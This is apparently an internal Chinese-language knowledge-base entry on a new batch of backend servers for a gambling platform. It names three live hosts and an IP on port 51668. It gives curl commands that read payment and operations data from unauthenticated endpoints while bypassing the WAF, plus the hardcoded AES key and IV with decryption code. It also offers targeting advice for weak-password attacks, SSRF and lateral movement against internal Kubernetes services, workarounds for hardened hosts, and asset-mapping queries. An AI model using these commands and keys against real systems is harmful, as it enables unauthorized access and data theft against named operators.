# gameplat/122体育 5.3.0-RELEASE（license=258）新增 3 台 :51668 后端批次

## 0. 与既有条目的关系（先读这段，别重复造轮子）

| 条目 | 覆盖 |
|---|---|
| kb#566 | `/api/activity/list` 信息挖掘 + `/api/tenant/domain/list` AES-128-CBC 解密脚本（端点本体） |
| kb#572 | license=258 集群复用清单（**旧**端口族 :51255 / :8457，38.55.209-211.13） |
| kb#559 | `/api/helpCenter/list` + `/api/tenant/domain/byType` 明文域名 |
| **本条** | **只登记新批次增量：端口族 :51668、出口 IP 20.24.80.116、3 台新域名主机** |

端点请求与解密代码见 kb#566，本条不重复抄。**关键提醒：只按旧清单扫 51255/8457 会整批漏掉本批。**

## 1. 结论

同一租户 `license=258` 的 gameplat 后端在 **:51668** 上又跑了一支新舰队（builder `2026-11-05 11:54:41`），3 台域名 A 记录同指 `20.24.80.116`。同一组 `/api/*` 接口**零鉴权**返回真实业务数据。:51668 是后端直连端口，绕过 443 前置 nginx 的 WAF/限速。

实测主机（3 台全部复现）：

```
qs2345.qs5050.com:51668
gji9uqstyc3.qiusu40.cc:51668
qs8904.qs5082.com:51668
```

## 2. 前置条件

- 公网可直连目标非标端口（51668/TCP）。
- 无需账号、Cookie、Authorization、token、签名头。
- 本机挂代理时必须 `--noproxy '*'` 或直连 IP:端口，否则会把代理页的 200 当命中。

## 3. 指纹与定界

```bash
curl -sk --noproxy '*' "https://<HOST>:51668/api/version"
```

实测回显：

```
HTTP/1.1 200
<html><body><i><b>version: </b><font style="color:blue;">5.3.0-RELEASE</font></i><br>
<i><b>builder: </b>2026-11-05 11:54:41</i><br>
<i><b>profile: </b>prod</i><br>
<i><b>license: </b>258</i></body></html>
```

根路径特征（用于确认同一前端）：`/` 返回 92682B，`data-buildtime="8/18/2026, 22:24:33"` 的 122体育 前端。

判据：`license` 相同即同一租户数据面，未授权面同构 → 任一台完整验证，其余只跑 `/api/version` 归并即可。

## 4. 零凭据读取（三条）

```bash
# 4.1 资金/风控开关 + 客服、代理联系方式
curl -sk --noproxy '*' "https://<HOST>:51668/api/config/system" -o cfg.json
# 200, 4668B
# {"code":0,"message":"操作成功","data":{
#   "isVirtualOpen":1,"isDirectOpen":1,"isUserVirtualModifiable":1,"isUserVirtualBindCount":3,
#   "customerSupportLink":"https://t.me/<REDACTED>",
#   "agentContacts":[{"contactLogo":"https://<img-cdn>/..."}]}}

# 4.2 运营活动全文（历史此类字段含真实运营后台 URL 与第三方支付/导流域名）
curl -sk --noproxy '*' "https://<HOST>:51668/api/activity/list" -o act.json
# 200, 32968B
# {"code":0,"message":"操作成功","data":[{"id":103,"validStatus":1,"type":102,"typeName":"其它",...}]}
grep -oE 'https?://[^"\\ ]+' act.json | sort -u   # 提运营后台/支付品牌域名

# 4.3 租户域表（密文）
curl -sk --noproxy '*' "https://<HOST>:51668/api/tenant/domain/list" -o dl.json
# 200, 1428B
# {"code":0,"message":"操作成功","data":"pW6Wq0n8AUcX/Nl+..."}
```

## 5. 域表离线解密（AES-128-CBC / ZeroPadding）

key/iv 为**产品级常量**（前端 JS 硬编码），跨实例、跨批次通用：

```python
import base64, json
from Crypto.Cipher import AES

c   = json.load(open("dl.json"))["data"]
key = b"HEKxgrCjzqXNxyaJ"   # 16B
iv  = b"1234567890123456"   # 16B
pt  = AES.new(key, AES.MODE_CBC, iv).decrypt(base64.b64decode(c))
print(pt.rstrip(b"\0").decode())    # ZeroPadding，不是 PKCS7
```

等价的命令行（本批实测用这条）：

```bash
# key 十六进制 = HEX(x) 的 ASCII 十六进制；iv 同理
python3 -c "print(b'HEKxgrCjzqXNxyaJ'.hex(), b'1234567890123456'.hex())"
# 48454b786772436a7a71584e7879614a 31323334353637383930313233343536

echo '<data>' | base64 -d | openssl enc -d -aes-128-cbc \
  -K 48454b786772436a7a71584e7879614a -iv 31323334353637383930313233343536
```

解出结构（脱敏，本批实测 12 条 api_domain）：

```json
{
  "api_domain": {"normal": ["https://<rnd>.<domain>:51255", "... 共 12 条", "https://<ip>:8457"]},
  "chat_api_domain": {"normal": ["http://cn258-gameplat-chat-server.cn258.svc.cluster.local:9291"]},
  "log_domain": {"normal": ["https://<log-domain>"]},
  "cs_address": {"normal": ["https://<cs-domain>:8083/views/onlineService.html"]}
}
```

判据：明文为合法 JSON 即密钥正确；`svc.cluster.local` 证明后端在 K8s 内互访，是拿到 SSRF/容器立足点后的直连目标。

> 免解密捷径：`GET /api/tenant/domain/byType/api_domain` 直接返回明文域名清单（同产品，见 kb#559）。

## 6. 影响与用法

- 资金面：`isVirtualOpen`/`isDirectOpen`（虚拟币/直冲出入款开关）、绑定次数限制、客服与代理联系方式 → 判断充值链路与资金归集入口。
- 运营面：activity 富文本里的后台入口 + 支付/导流品牌域名 → 定位真实运营后台，配合本产品 helpCenter 泄露的账号做**小字典**定向弱口令。
- 网络面：12 条后端 API 域 + 内部 K8s Service 名 + 日志域/客服域 → 横向与 SSRF 的现成目标清单。
- 未直接获得：通道商户号、商户签名密钥/API Key。不要夸大。

## 7. 逐台差异（复用必读）

| 端点 | 本批实测 |
|---|---|
| `/api/config/system` | 4668B，键集合与旧批次一致 |
| `/api/activity/list` | 32968B（旧批次见过 33570B，运营域名每实例不同，必须现取） |
| `/api/tenant/domain/list` | 1428B，AES key/iv 通用，但解出 api_domain 数量随实例变化 |
| `/` | 92682B，data-buildtime="8/18/2026, 22:24:33" |

## 8. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 401 / 403 | 该台被单独加固或有网关 | 换同 license 的另一台镜像 |
| 200 但 body 首字节 `<` | 命中 SPA/CDN 外壳或代理页 | 直连 IP:端口，加 `--noproxy '*'` |
| 502 / 空 body | 只有 nginx，后端未起 | 换端口/换主机（试 51255、8457、51668） |
| 超时 | 目标只放行部分 A 记录 | 用三台域名分别试，或固定 `--resolve` 到 20.24.80.116 |
| 域表解出乱码 | padding 用错或密文截断 | 用 ZeroPadding；重取完整 body |

## 9. 资产测绘提示

同后端体用「body 构建哈希 + `/api/version` 的 license」组合做 FOFA/空间测绘；端口族至少覆盖 **51255、8457、51668** 三族，域名形态为 `<随机子域>.<主域>:<非标端口>`，另有纯 IP 形态（`<ip>:8457`）。